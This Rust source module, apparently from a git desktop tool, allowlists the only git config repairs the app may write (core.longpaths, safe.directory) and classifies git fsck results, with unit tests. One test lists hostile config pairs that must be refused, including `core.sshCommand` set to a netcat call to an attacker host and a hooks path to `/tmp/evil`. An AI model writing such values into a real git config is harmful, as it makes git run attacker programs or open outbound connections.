//! The narrow set of git settings this application will write on the user's
//! behalf when a measured failure names one (DESIGN.md 2.10.4 「可一键修复」 rows).
//!
//! Why a dedicated allowlist module exists
//! ---------------------------------------
//! The recovery dialog offers [`crate::domain::errorscan::Recovery::SetConfigAndRetry`]
//! and [`crate::domain::errorscan::Recovery::TrustRepository`], and the wire type
//! that reaches the UI (`api::RecoveryDto`) carries the setting and value as plain
//! strings. The UI is untrusted input from the engine's point of view: a renderer
//! bug, a tampered bundle or a future code path that echoes a stored recovery back
//! could otherwise ask the command layer to write *any* key to *any* config file.
//! Git config is not inert data — `core.fsmonitor`, `core.hooksPath`,
//! `diff.external`, `core.pager`, `credential.helper` and `alias.*` all name
//! programs or change what later runs, which is exactly the class of setting
//! DESIGN.md 4.10 puts behind the trust banner. So the write lane takes the pair,
//! re-derives it from this list, and refuses everything else with a stable code
//! rather than trusting what arrived.
//!
//! What is *not* here, deliberately
//! --------------------------------
//! Only settings that satisfy all four rules below. Anything else gets the manual
//! steps the dialog already shows.
//! 1. The failure message that mints the recovery names this exact setting
//!    (measured stderr, quoted on the arm), so the write is git's documented
//!    remedy rather than a guess.
//! 2. Writing it cannot lose the user's bytes and cannot execute anything.
//! 3. It is idempotent: writing it twice leaves one effective entry, so a retry
//!    after a second failure cannot accumulate state (measured: `git config
//!    --global --add safe.directory <same path>` run twice stores two identical
//!    lines and `git config --global --unset safe.directory` then refuses with
//!    rc 5 `warning: safe.directory has multiple values` — a duplicate is not
//!    merely untidy, it makes the entry impossible to remove with the obvious
//!    command. Hence the read-before-write check in [`ConfigRepair::needs_write`].)
//! 4. The scope is the narrowest one that fixes the failure (see
//!    [`ConfigScope`] for why the two settings differ).

use crate::domain::errorscan::Recovery;

use std::path::Path;

/// Which config file a repair writes, and with which git operation.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ConfigScope {
    /// `git config <key> <value>` inside the repository, i.e. `.git/config`.
    ///
    /// Basis for choosing repository scope: the long-path limit is a property of
    /// *this* checkout's paths, so a user who hits it in one repository should not
    /// silently change git's behaviour for every other repository on the machine.
    /// A repository-local value also wins over a global one in git's own
    /// precedence order, which is what makes the retry work without touching
    /// shared state.
    Repository,
    /// `git config --global --add <key> <value>` — a *multi-valued* append to
    /// `~/.gitconfig`.
    ///
    /// Basis for the global scope: `safe.directory` is an ownership allow-list
    /// git consults before it will open a foreign-owned directory at all, so a
    /// repository-local entry cannot help — git refuses the repository before it
    /// reads its config. Measured on this machine (2026-12, git 2.56.0.windows.2):
    /// the `dubious ownership` refusal itself prints
    /// `git config --global --add safe.directory <path>`, so this is git's own
    /// instruction, including `--add` rather than `=`.
    GlobalAppend,
}

/// The value half of a repair. Separate from a plain string because the two
/// allowlisted settings differ in where their value comes from, and getting that
/// wrong is a security bug: a path taken from git's message text would let a
/// crafted remote/repository decide what this program writes to the user's global
/// config.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RepairValue<'a> {
    /// A literal fixed at the call site in this module.
    Static(&'static str),
    /// The *session's own* repository root, normalised by
    /// [`safe_directory_entry`]. Never parsed from git's output.
    SessionRoot(&'a Path),
}

impl RepairValue<'_> {
    /// The text this value writes. Kept total (`&str` for the static arm, owned
    /// only when a normalisation had to happen) so callers can interpolate it into
    /// a confirmation line without handling two cases.
    pub fn render(&self) -> String {
        match self {
            Self::Static(value) => (*value).to_string(),
            Self::SessionRoot(root) => safe_directory_entry(root),
        }
    }
}

/// One setting the application may write. `message_key` names the sentence the
/// UI shows *after* a successful write — it belongs to the engine's message
/// catalog (4.11) because the fact being reported ("the repository now allows
/// long paths") is an engine fact, not a screen string.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ConfigRepair {
    /// The git config key, exactly as git spells it.
    pub setting: &'static str,
    /// Where it goes and how.
    pub scope: ConfigScope,
    /// Key the UI resolves for its post-write confirmation line.
    pub message_key: &'static str,
    /// Where the written text comes from. This is a *function of the repair*, not
    /// of the request, so a caller can never supply the value: `safe.directory`
    /// takes the session's own root and `core.longpaths` a literal.
    value: RepairValueKind,
}

/// Which of the two [`RepairValue`] shapes a repair uses, stored so the struct
/// stays `Copy` (a borrowed [`std::path::Path`] would not).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum RepairValueKind {
    Literal(&'static str),
    /// See [`RepairValue::SessionRoot`] — the discriminator carries no path, the
    /// caller supplies it to [`ConfigRepair::value_for`].
    Root,
}

impl ConfigRepair {
    /// The value this repair writes, with the session root substituted where the
    /// repair needs one. An empty string means the value was rejected (see
    /// [`safe_directory_entry`]) and the caller must refuse the write.
    pub fn value_for<'r>(&self, root: &'r Path) -> RepairValue<'r> {
        match self.value {
            RepairValueKind::Literal(text) => RepairValue::Static(text),
            RepairValueKind::Root => RepairValue::SessionRoot(root),
        }
    }
}

/// `core.longpaths` — the one setting the long-path refusal names.
///
/// Basis for the value: `core.longpaths` is a boolean git parses through its
/// `git_config_bool()`; the refusal rule in `domain::errorscan`
/// (`Diagnosis::LongPathsBlocked` / `LongPathsWarning`, measured
/// `Filename too long`) mints `SetConfigAndRetry { setting: "core.longpaths",
/// value: "true" }`, and "true" is the spelling git itself prints in its hint
/// (`hint: Enable long path support with 'git config core.longpaths true'`).
/// Writing `"1"` would work in git but would round-trip as a different string
/// than the one the user was shown, so the literal from the hint is used.
pub const LONG_PATHS: ConfigRepair = ConfigRepair {
    setting: "core.longpaths",
    scope: ConfigScope::Repository,
    message_key: "recovery.applied.longpaths",
    value: RepairValueKind::Literal("true"),
};

/// `safe.directory` — the ownership allow-list entry (see [`ConfigScope::GlobalAppend`]).
pub const SAFE_DIRECTORY: ConfigRepair = ConfigRepair {
    setting: "safe.directory",
    scope: ConfigScope::GlobalAppend,
    message_key: "recovery.applied.trusted",
    value: RepairValueKind::Root,
};

/// Maps a setting name coming from the wire onto the allowlisted repair it is
/// allowed to mean.
///
/// The `value` argument is checked, not trusted: a pair whose value differs from
/// the one this module fixes is refused, so a renderer cannot ask for
/// `core.longpaths=false` (a write that would undo a working setting) or reuse the
/// key as a channel for something else. `None` means "refuse, show the manual
/// steps", which is what the dialog does for every non-allowlisted
/// `SetConfigAndRetry` — the recovery label still appears, only the one-click
/// button is withheld.
pub fn repair_for(setting: &str, value: &str) -> Option<ConfigRepair> {
    match (setting, value) {
        ("core.longpaths", "true") => Some(LONG_PATHS),
        _ => None,
    }
}

/// The engine-side derivation: what the command layer may do about one recovery
/// without being told again. This is the path the UI should take — it sends the
/// diagnosis, the engine re-derives the write — and [`repair_for`] is the fallback
/// for the pair the current wire type already carries.
pub fn repair_of(action: &Recovery) -> Option<ConfigRepair> {
    repair_for_request(match action {
        Recovery::SetConfigAndRetry { setting, value } => RepairRequest::Setting { setting, value },
        Recovery::TrustRepository => RepairRequest::Trust,
        _ => RepairRequest::Other,
    })
}

/// One repair request as it reaches the application layer.
///
/// Why this exists next to [`repair_of`]
/// ------------------------------------
/// [`Recovery`] carries `&'static str` payloads, so a setting/value pair that
/// arrives over IPC as owned text cannot be turned back into one — and a second
/// `match` that re-derives "which recovery means which write" from the wire type
/// would be a second allowlist to keep in step, which is precisely the failure mode
/// this module exists to prevent. So the application layer maps its DTO onto this
/// three-arm shape (a mechanical translation that decides nothing) and both roads
/// go through [`repair_for_request`]. A repair added to [`repair_of`] is therefore
/// automatically reachable from the wire, and one removed is automatically refused.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum RepairRequest<'a> {
    /// The `SetConfigAndRetry` pair the UI echoed back. Both halves are untrusted.
    Setting { setting: &'a str, value: &'a str },
    /// The `TrustRepository` recovery: no payload, because the value is the
    /// session's own root (see [`RepairValue::SessionRoot`]).
    Trust,
    /// A recovery that has no automatic write. Refused rather than guessed, which
    /// is also what makes a *new* recovery arm safely un-clickable before a repair
    /// is written for it.
    Other,
}

/// The single allowlist decision: which write, if any, a request entitles the
/// application to perform.
pub fn repair_for_request(request: RepairRequest<'_>) -> Option<ConfigRepair> {
    match request {
        RepairRequest::Setting { setting, value } => repair_for(setting, value),
        RepairRequest::Trust => Some(SAFE_DIRECTORY),
        RepairRequest::Other => None,
    }
}

/// Whether the write would change anything, so an already-effective setting
/// short-circuits into a plain retry instead of a redundant file write.
///
/// `wanted` is the rendered value ([`RepairValue::render`]) and `current` git's own
/// answer for the scope being written: the single effective value for
/// [`ConfigScope::Repository`] (`git config --get`), every entry of the list for
/// [`ConfigScope::GlobalAppend`] (`git config --global --get-all`). Both may be
/// empty when the key is unset — which is the common case, since a setting that
/// already worked would not have produced this failure.
pub fn needs_write(repair: ConfigRepair, wanted: &str, current: &[String]) -> bool {
    match repair.scope {
        // A boolean that already reads `true`: nothing to do. Compared
        // case-insensitively because git's own boolean grammar accepts `True`/`TRUE`
        // and a repository written by another tool may spell it that way.
        ConfigScope::Repository => !current
            .first()
            .is_some_and(|value| value.eq_ignore_ascii_case(wanted)),
        // The list is compared through the same normalisation as the write, because
        // git compares entries literally: a backslash-spelled entry and a
        // forward-slash-spelled one are two entries to git even though both match
        // the same directory — and two entries make the value undeletable with the
        // obvious command (measured rc 5, see this module's header).
        ConfigScope::GlobalAppend => !current
            .iter()
            .any(|entry| normalise_entry(entry) == normalise_entry(wanted)),
    }
}

/// Normalises one `safe.directory` entry for comparison.
///
/// Basis for the rules: git prints the path it wants in forward-slash form
/// (`… safe.directory D:/item/…`), and Windows path comparison is
/// case-insensitive with a tolerated trailing separator, so those are the only
/// three differences that should not produce a second entry. Nothing more is
/// canonicalised (no `..` resolution, no short-name expansion) because git does
/// not do that either — it does a literal prefix test against the directory it
/// is about to open, and inventing a smarter comparison here would risk
/// *under*-writing the entry the user needs.
pub(crate) fn normalise_entry(entry: &str) -> String {
    let mut out: String = entry.replace('\\', "/");
    while out.len() > 1 && out.ends_with('/') {
        out.pop();
    }
    out.make_ascii_lowercase();
    out
}

/// The exact text written for a repository root, in the form git itself prints.
pub fn safe_directory_entry(root: &Path) -> String {
    let raw = root.to_string_lossy().replace('\\', "/");
    let trimmed = raw.trim_end_matches('/');
    // An empty result would mean a filesystem root (`C:/`), which git's prefix
    // test would apply to every repository on the drive. That is far broader than
    // "trust this repository", so it is not written; the caller reports the
    // refusal and the manual steps instead.
    if trimmed.chars().count() <= 3 {
        return String::new();
    }
    trimmed.to_string()
}

/// What an integrity scan means for the user (DESIGN.md 2.10.4 「对象损坏 → 运行
/// fsck / 重新克隆」, 2.10.4 `recovery.run_fsck`).
///
/// Why a verdict type exists instead of forwarding `FsckOutput`
/// ------------------------------------------------------------
/// Measured on this machine (2026-12, git 2.56.0.windows.2), an integrity scan is
/// not a single yes/no: the *stream* the findings arrive on and the exit code both
/// vary with the failure mode, and one exit code is shared with harmless reports.
/// A dialog that simply showed "exit code 2 = corrupt", or that treated a non-zero
/// code as damage, would lie to users whose repositories are fine. So the raw
/// result is classified here, in the layer that owns the taxonomy, and every arm
/// below is anchored to a probe rather than to git's documentation prose.
///
/// The four measured shapes
/// -----------------------
/// | probe | rc | stream | text |
/// |---|---|---|---|
/// | healthy repository | 0 | (both empty) | — |
/// | repository whose commit was reset away | 0 | (both empty) | — (the rewritten commit stays reachable through the reflog, so no "dangling" line appears even with `--dangling`) |
/// | deleted loose **blob** | 2 | stdout | `missing blob <oid>` |
/// | deleted loose **tree** reachable from HEAD | 10 | stdout | `broken link from  commit <oid>` / `              to    tree <oid>` / `missing tree <oid>` |
/// | deleted loose **tree** reachable from HEAD | 10 | stderr | `error: <oid>: invalid sha1 pointer in cache-tree of .git/index` |
/// | loose object overwritten with garbage | 128 | stderr | `error: inflate: data stream error (incorrect header check)`, `error: unable to unpack <oid> header`, `fatal: loose object <oid> (stored in .git/objects/…) is corrupt` |
///
/// `--connectivity-only` was measured to produce the identical text and code in the
/// last three rows while skipping the tree/blob *content* walk, which is the whole
/// reason the scan is cheap enough to run from a dialog.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum FsckVerdict {
    /// rc 0 with no report lines: nothing to tell the user beyond "the scan found
    /// nothing", which is what the success arm of the recovery row shows.
    Clean,
    /// Unreachable-but-intact objects were reported. Kept as an arm although no
    /// probe produced one (reflogs kept every rewritten commit reachable here)
    /// because git *does* print these once reflogs expire, and the sentence for it
    /// is "this is normal, run `git gc`" — never "your repository is damaged".
    UnreachableObjects { report: String },
    /// Objects referenced by history cannot be read. The repository is damaged;
    /// re-cloning or restoring from a remote is the honest advice, which is why the
    /// arm is separate from [`Self::UnreachableObjects`].
    Corrupted {
        /// `true` when a reachable object is missing outright (the `broken link`
        /// / `missing <type>` family, rc 10) rather than only unreadable. Both
        /// mean damage; this distinguishes "history is incomplete" from "an object
        /// is there but won't inflate", which changes what a user tries first.
        missing_reachable: bool,
        report: String,
    },
    /// The scan failed in a way this classification does not cover. Carries the
    /// clipped text so the dialog can show it under "show details" instead of
    /// inventing a verdict — the same posture as
    /// [`crate::domain::errorscan::Diagnosis::Unknown`].
    Unclassified { code: i32, report: String },
}

impl FsckVerdict {
    /// Key the UI resolves for the line it shows after running the scan (engine
    /// catalog, 4.11 — the fact being reported is an engine fact).
    pub fn message_key(&self) -> &'static str {
        match self {
            Self::Clean => "recovery.fsck.clean",
            Self::UnreachableObjects { .. } => "recovery.fsck.unreachable",
            Self::Corrupted { .. } => "recovery.fsck.corrupt",
            Self::Unclassified { .. } => "recovery.fsck.unclassified",
        }
    }

    /// Whether the scan found damage the user has to act on. Kept separate from
    /// [`Self::message_key`] so a caller cannot accidentally treat
    /// [`Self::Unclassified`] as "probably fine" — an unreadable answer is not an
    /// all-clear.
    pub fn is_damaged(&self) -> bool {
        matches!(self, Self::Corrupted { .. })
    }

    /// Whether a reachable object is missing outright rather than only unreadable
    /// (see [`Self::Corrupted`]). `false` for every other arm, so a caller can
    /// branch on "history is incomplete" without matching the taxonomy again.
    pub fn missing_reachable(&self) -> bool {
        matches!(
            self,
            Self::Corrupted {
                missing_reachable: true,
                ..
            }
        )
    }

    /// The clipped text behind 「显示详细信息」. Empty only for [`Self::Clean`],
    /// which is the point: every arm that is not a clear answer carries the raw
    /// lines, because the sentence alone cannot tell the user *which* object.
    pub fn report(&self) -> &str {
        match self {
            Self::Clean => "",
            Self::UnreachableObjects { report }
            | Self::Corrupted { report, .. }
            | Self::Unclassified { report, .. } => report,
        }
    }
}

/// One integrity scan, as measured, plus the one piece of repository context that
/// changes what its findings mean.
///
/// `partial_clone` exists because a promisor remote *legitimately* has objects that
/// are not local, so the `missing <type>` family means "lazily fetched later" there
/// and not "history is incomplete". The probe for this was inconclusive on this
/// machine (`git clone --filter=blob:none file:///…` fell back to a local clone and
/// left `extensions.partialClone` unset, so no partial repository was actually
/// scanned), which is precisely why the flag is an input the caller supplies from
/// `extensions.partialClone` instead of something inferred from the scan text:
/// inferring it from an untested assumption is how a repository gets called healthy
/// or damaged by accident.
#[derive(Clone, Copy, Debug)]
pub struct FsckScan<'a> {
    pub code: i32,
    pub stdout: &'a str,
    pub stderr: &'a str,
    pub partial_clone: bool,
}

/// Classifies one integrity scan. See [`FsckVerdict`] for the measurements this is
/// built from.
///
/// Findings are read from stdout *and* stderr on purpose: the deleted-blob probe
/// writes to stdout while the corrupted-object probe writes to stderr, so picking
/// one stream would silently miss a real failure. The text is matched on the
/// markers git prints, never on the exit code alone — rc 2 also covers reports that
/// are not damage, and rc 128 is git's generic fatal code.
pub fn classify_fsck(scan: FsckScan<'_>) -> FsckVerdict {
    let report = combined_report(scan.stdout, scan.stderr);
    let haystack = report.to_lowercase();
    let damaged = has_corruption_marker(&haystack);
    // A `missing …` line is only damage when the object was supposed to be here.
    let absent = !scan.partial_clone && has_missing_marker(&haystack);

    // Order matters: damage outranks unreachable objects, because a repository can
    // report both and only the damage needs an action.
    if damaged || absent {
        return FsckVerdict::Corrupted {
            missing_reachable: absent,
            report,
        };
    }
    if scan.code == 0 && report.is_empty() {
        return FsckVerdict::Clean;
    }
    if haystack.contains("dangling ") || haystack.contains("unreachable ") {
        return FsckVerdict::UnreachableObjects { report };
    }
    // Anything else — including rc 0 with unrecognised output, where git exited
    // happily but printed something (progress banners on older git, notices from
    // third-party object tiers). Reporting damage would be a false alarm, and
    // reporting "clean" would hide text the user may need.
    FsckVerdict::Unclassified {
        code: scan.code,
        report,
    }
}

/// The damage markers, each one from a probe rather than from documentation:
/// `is corrupt` and `unable to unpack` come from the overwritten-loose-object run
/// (rc 128), `broken link` and `invalid sha1 pointer` from the deleted-tree run
/// (rc 10), `unable to read` is the wording git uses when an object cannot be
/// inflated or read from a pack (same family, and `domain::errorscan` already keys
/// its [`crate::domain::errorscan::Diagnosis::ObjectCorrupt`] on the corrupt
/// wording for the same reason).
fn has_corruption_marker(haystack_lower: &str) -> bool {
    [
        "is corrupt",
        "unable to unpack",
        "broken link",
        "invalid sha1 pointer",
        "invalid sha256 pointer",
        "unable to read",
    ]
    .iter()
    .any(|marker| haystack_lower.contains(marker))
}

/// The "reachable object is absent" family (measured: `missing blob <oid>` rc 2,
/// `missing tree <oid>` rc 10). Checked independently of [`has_corruption_marker`]
/// so the deleted-blob case — whose rc-2 stdout carries no `broken link` line — is
/// still marked as history being incomplete.
fn has_missing_marker(haystack_lower: &str) -> bool {
    haystack_lower.contains("missing blob ")
        || haystack_lower.contains("missing tree ")
        || haystack_lower.contains("missing commit ")
        || haystack_lower.contains("missing tag ")
        || haystack_lower.contains("broken link")
}

/// stdout then stderr, clipped to the one ceiling the failure dialog already uses.
fn combined_report(stdout: &str, stderr: &str) -> String {
    let joined = if stdout.is_empty() {
        stderr.to_string()
    } else if stderr.is_empty() {
        stdout.to_string()
    } else {
        format!("{stdout}{stderr}")
    };
    crate::domain::errorscan::clip(&joined)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_the_measured_pairs_are_allowed() {
        assert_eq!(repair_for("core.longpaths", "true"), Some(LONG_PATHS));
        // Refused: values that undo a working setting, alternate boolean spellings
        // (the pair must match what the user was *shown*), and every key that can
        // name a program.
        for (setting, value) in [
            ("core.longpaths", "false"),
            ("core.longpaths", "1"),
            ("core.longpaths", "yes"),
            ("safe.directory", "C:/"),
            ("core.fsmonitor", "true"),
            ("core.hooksPath", "/tmp/evil"),
            ("diff.external", "calc"),
            ("core.pager", "calc"),
            ("credential.helper", "store"),
            ("alias.sh", "!sh -c"),
            ("core.sshCommand", "nc attacker 4444"),
            ("", ""),
        ] {
            assert_eq!(
                repair_for(setting, value),
                None,
                "`{setting}={value}` must never be written from a recovery"
            );
        }
    }

    #[test]
    fn recovery_arms_map_to_their_repair() {
        assert_eq!(
            repair_of(&Recovery::SetConfigAndRetry {
                setting: "core.longpaths",
                value: "true"
            }),
            Some(LONG_PATHS)
        );
        assert_eq!(
            repair_of(&Recovery::SetConfigAndRetry {
                setting: "core.editor",
                value: "calc"
            }),
            None,
            "a diagnosis that names a non-allowlisted key keeps its manual steps"
        );
        assert_eq!(repair_of(&Recovery::TrustRepository), Some(SAFE_DIRECTORY));
        for unrelated in [
            Recovery::NoSafeAction,
            Recovery::PullThenRetry,
            Recovery::StashThenRetry,
            Recovery::DiscardUntrackedAndRetry,
            Recovery::RunFsck,
            Recovery::ReviewHostKey,
            Recovery::RetrySameCommand,
            // A navigation arm: the fix it points at is a key the *user* picks
            // (`user.signingkey`, `gpg.program`), never a value this module may
            // write, so the allowlist must stay shut for it.
            Recovery::OpenSigningSettings,
        ] {
            assert_eq!(repair_of(&unrelated), None);
        }
    }

    #[test]
    fn an_effective_setting_skips_the_write() {
        assert!(!needs_write(LONG_PATHS, "true", &["true".to_string()]));
        assert!(
            needs_write(LONG_PATHS, "true", &[]),
            "no entry at all means the refusal is still live"
        );
        assert!(needs_write(LONG_PATHS, "true", &["false".to_string()]));
        assert!(
            !needs_write(LONG_PATHS, "true", &["True".to_string()]),
            "git's boolean grammar accepts this spelling; writing again is churn"
        );
    }

    #[test]
    fn a_list_entry_is_matched_across_spellings_but_not_wildcards() {
        let root = Path::new("D:/item/ai-git/repo");
        let wanted = SAFE_DIRECTORY.value_for(root).render();
        assert_eq!(wanted, "D:/item/ai-git/repo");
        assert!(!needs_write(
            SAFE_DIRECTORY,
            &wanted,
            &["D:\\item\\ai-git\\repo\\".to_string()]
        ));
        assert!(!needs_write(
            SAFE_DIRECTORY,
            &wanted,
            &["d:/item/ai-git/repo".to_string()]
        ));
        assert!(needs_write(
            SAFE_DIRECTORY,
            &wanted,
            &["D:/item/ai-git/other".to_string()]
        ));
        assert!(
            needs_write(SAFE_DIRECTORY, &wanted, &[]),
            "an empty list cannot already contain the entry"
        );
    }

    #[test]
    fn repairs_carry_their_own_value() {
        let root = Path::new(r"D:\work\project");
        assert_eq!(
            LONG_PATHS.value_for(root).render(),
            "true",
            "a boolean repair ignores the repository entirely"
        );
        assert_eq!(
            SAFE_DIRECTORY.value_for(root).render(),
            "D:/work/project",
            "the value is the session root, in the form git prints"
        );
    }

    #[test]
    fn entry_normalisation_leaves_what_git_needs() {
        assert_eq!(
            safe_directory_entry(Path::new(r"D:\item\ai-git\repo")),
            "D:/item/ai-git/repo"
        );
        assert_eq!(
            safe_directory_entry(Path::new("D:/item/ai-git/repo/")),
            "D:/item/ai-git/repo"
        );
        assert_eq!(
            safe_directory_entry(Path::new("/home/user/repo")),
            "/home/user/repo",
            "a POSIX path must survive untouched"
        );
        assert_eq!(
            safe_directory_entry(Path::new("C:/")),
            "",
            "a drive root would trust every repository on the volume"
        );
        assert_eq!(safe_directory_entry(Path::new("/")), "");
        // Normalisation must not collapse distinct repositories that share a prefix.
        assert_ne!(
            normalise_entry("D:/item/ai-git/repo"),
            normalise_entry("D:/item/ai-git/repo2")
        );
    }

    #[test]
    fn every_repair_names_a_message_and_a_distinct_scope() {
        // The dialog shows one confirmation per write; two repairs sharing a key
        // would report the wrong fact.
        assert_eq!(LONG_PATHS.message_key, "recovery.applied.longpaths");
        assert_eq!(SAFE_DIRECTORY.message_key, "recovery.applied.trusted");
        assert_ne!(LONG_PATHS.message_key, SAFE_DIRECTORY.message_key);
        assert_eq!(LONG_PATHS.scope, ConfigScope::Repository);
        assert_eq!(SAFE_DIRECTORY.scope, ConfigScope::GlobalAppend);
        assert_ne!(
            LONG_PATHS.setting, SAFE_DIRECTORY.setting,
            "the two repairs must not target the same key"
        );
    }

    /// The four probe transcripts, verbatim from `.tmp/recprobe3` (2026-12-08, git
    /// 2.56.0.windows.2) with the repository paths generalised. Kept as written by
    /// git — including the two-space alignment in `broken link from  commit` —
    /// because the whole point of these fixtures is that the markers were observed,
    /// not imagined.
    const MISSING_BLOB_STDOUT: &str = "missing blob 4cdb2265d30204be5463b38174b2e8e717982405\n";
    const BROKEN_TREE_STDOUT: &str = "broken link from  commit f729ba0640221bb68727f1ce2bb2e0656384b24d\n              to    tree f4b354863caa9cea99b95422c9dab70465757d87\nmissing tree f4b354863caa9cea99b95422c9dab70465757d87\n";
    const BROKEN_TREE_STDERR: &str = "error: f4b354863caa9cea99b95422c9dab70465757d87: invalid sha1 pointer in cache-tree of .git/index\n";
    const CORRUPT_STDERR: &str = "error: inflate: data stream error (incorrect header check)\nerror: unable to unpack 8b137891791fe96927ad78e64b0aad7bded08bdc header\nerror: inflate: data stream error (incorrect header check)\nerror: unable to unpack 8b137891791fe96927ad78e64b0aad7bded08bdc header\nfatal: loose object 8b137891791fe96927ad78e64b0aad7bded08bdc (stored in .git/objects/8b/137891791fe96927ad78e64b0aad7bded08bdc) is corrupt\n";

    fn scan<'a>(code: i32, stdout: &'a str, stderr: &'a str) -> FsckScan<'a> {
        FsckScan {
            code,
            stdout,
            stderr,
            partial_clone: false,
        }
    }

    #[test]
    fn a_healthy_repository_is_reported_clean() {
        let verdict = classify_fsck(scan(0, "", ""));
        assert_eq!(verdict, FsckVerdict::Clean);
        assert!(!verdict.is_damaged());
        assert_eq!(verdict.message_key(), "recovery.fsck.clean");
    }

    #[test]
    fn a_missing_blob_on_stdout_is_damage_even_though_git_did_not_fatal() {
        // Measured rc 2, finding on *stdout*, no `fatal:` line at all — the shape a
        // classifier that only read stderr or only looked for `fatal` would miss.
        let verdict = classify_fsck(scan(2, MISSING_BLOB_STDOUT, ""));
        match &verdict {
            FsckVerdict::Corrupted {
                missing_reachable,
                ref report,
            } => {
                assert!(missing_reachable);
                assert!(report.contains("missing blob"));
            }
            other => panic!("expected damage, got {other:?}"),
        }
        assert!(verdict.is_damaged());
    }

    #[test]
    fn a_broken_link_is_missing_history_across_both_streams() {
        let verdict = classify_fsck(scan(10, BROKEN_TREE_STDOUT, BROKEN_TREE_STDERR));
        match &verdict {
            FsckVerdict::Corrupted {
                missing_reachable,
                report,
            } => {
                assert!(missing_reachable);
                assert!(report.contains("broken link"));
                assert!(
                    report.contains("invalid sha1 pointer"),
                    "the stderr half must survive into the report, got {report:?}"
                );
            }
            other => panic!("expected damage, got {other:?}"),
        }
    }

    #[test]
    fn a_corrupt_object_is_damage_but_not_missing_history() {
        let verdict = classify_fsck(scan(128, "", CORRUPT_STDERR));
        match &verdict {
            FsckVerdict::Corrupted {
                missing_reachable, ..
            } => assert!(
                !missing_reachable,
                "nothing here says an object is absent: the next step is a fetch/clone \
                 of the damaged objects, not a hunt for deleted history"
            ),
            other => panic!("expected damage, got {other:?}"),
        }
        assert!(verdict.is_damaged());
        assert_eq!(verdict.message_key(), "recovery.fsck.corrupt");
    }

    #[test]
    fn unreachable_objects_are_never_reported_as_damage() {
        let verdict = classify_fsck(scan(
            0,
            "dangling commit 8b137891791fe96927ad78e64b0aad7bded08bdc\n",
            "",
        ));
        assert!(matches!(verdict, FsckVerdict::UnreachableObjects { .. }));
        assert!(!verdict.is_damaged());
        assert_eq!(verdict.message_key(), "recovery.fsck.unreachable");
    }

    #[test]
    fn a_partial_clone_is_not_told_its_history_is_incomplete() {
        // The same rc-2 stdout that means damage on a normal repository is expected
        // on a promisor clone, so the damage claim must not be made. `Unclassified`
        // rather than `Clean` is deliberate: the probe for this case was inconclusive
        // (see [`FsckScan::partial_clone`]), and an unread answer is not an all-clear.
        let verdict = classify_fsck(FsckScan {
            code: 2,
            stdout: MISSING_BLOB_STDOUT,
            stderr: "",
            partial_clone: true,
        });
        assert!(!verdict.is_damaged());
        match &verdict {
            FsckVerdict::Unclassified { code, report } => {
                assert_eq!(*code, 2);
                assert!(report.contains("missing blob"));
            }
            other => panic!("expected an honest unknown, got {other:?}"),
        }
    }

    #[test]
    fn an_unrecognised_answer_is_never_an_all_clear() {
        // rc 0 with text: informational on git's side, but this classifier will not
        // claim "nothing found" while a line exists the user cannot see.
        let noisy = classify_fsck(scan(0, "", "notice: some future git notice\n"));
        assert!(matches!(noisy, FsckVerdict::Unclassified { code: 0, .. }));
        assert!(!noisy.is_damaged());
        assert_eq!(noisy.message_key(), "recovery.fsck.unclassified");
        // A non-zero code with no marker at all (e.g. the repository vanished
        // mid-scan) is unknown, not "corrupt".
        let other = classify_fsck(scan(128, "", "fatal: not a git repository\n"));
        assert!(matches!(other, FsckVerdict::Unclassified { .. }));
        assert!(!other.is_damaged());
    }

    #[test]
    fn reports_share_the_failure_dialogs_clip_ceiling() {
        use crate::domain::errorscan::MAX_CAPTURED_STDERR;
        let long = "missing blob ".to_string() + &"a".repeat(MAX_CAPTURED_STDERR * 2);
        let verdict = classify_fsck(scan(2, &long, ""));
        let report = match verdict {
            FsckVerdict::Corrupted { report, .. } => report,
            other => panic!("expected damage, got {other:?}"),
        };
        assert!(
            report.len() <= MAX_CAPTURED_STDERR,
            "fsck reports must fit the same scrollable box as stderr ({})",
            report.len()
        );
    }

    #[test]
    fn every_verdict_speaks_a_distinct_sentence() {
        let keys = [
            FsckVerdict::Clean.message_key(),
            FsckVerdict::UnreachableObjects {
                report: String::new(),
            }
            .message_key(),
            FsckVerdict::Corrupted {
                missing_reachable: true,
                report: String::new(),
            }
            .message_key(),
            FsckVerdict::Unclassified {
                code: 1,
                report: String::new(),
            }
            .message_key(),
        ];
        for (i, a) in keys.iter().enumerate() {
            for (j, b) in keys.iter().enumerate() {
                if i != j {
                    assert_ne!(a, b, "{a} reused at {j}");
                }
            }
        }
    }
}
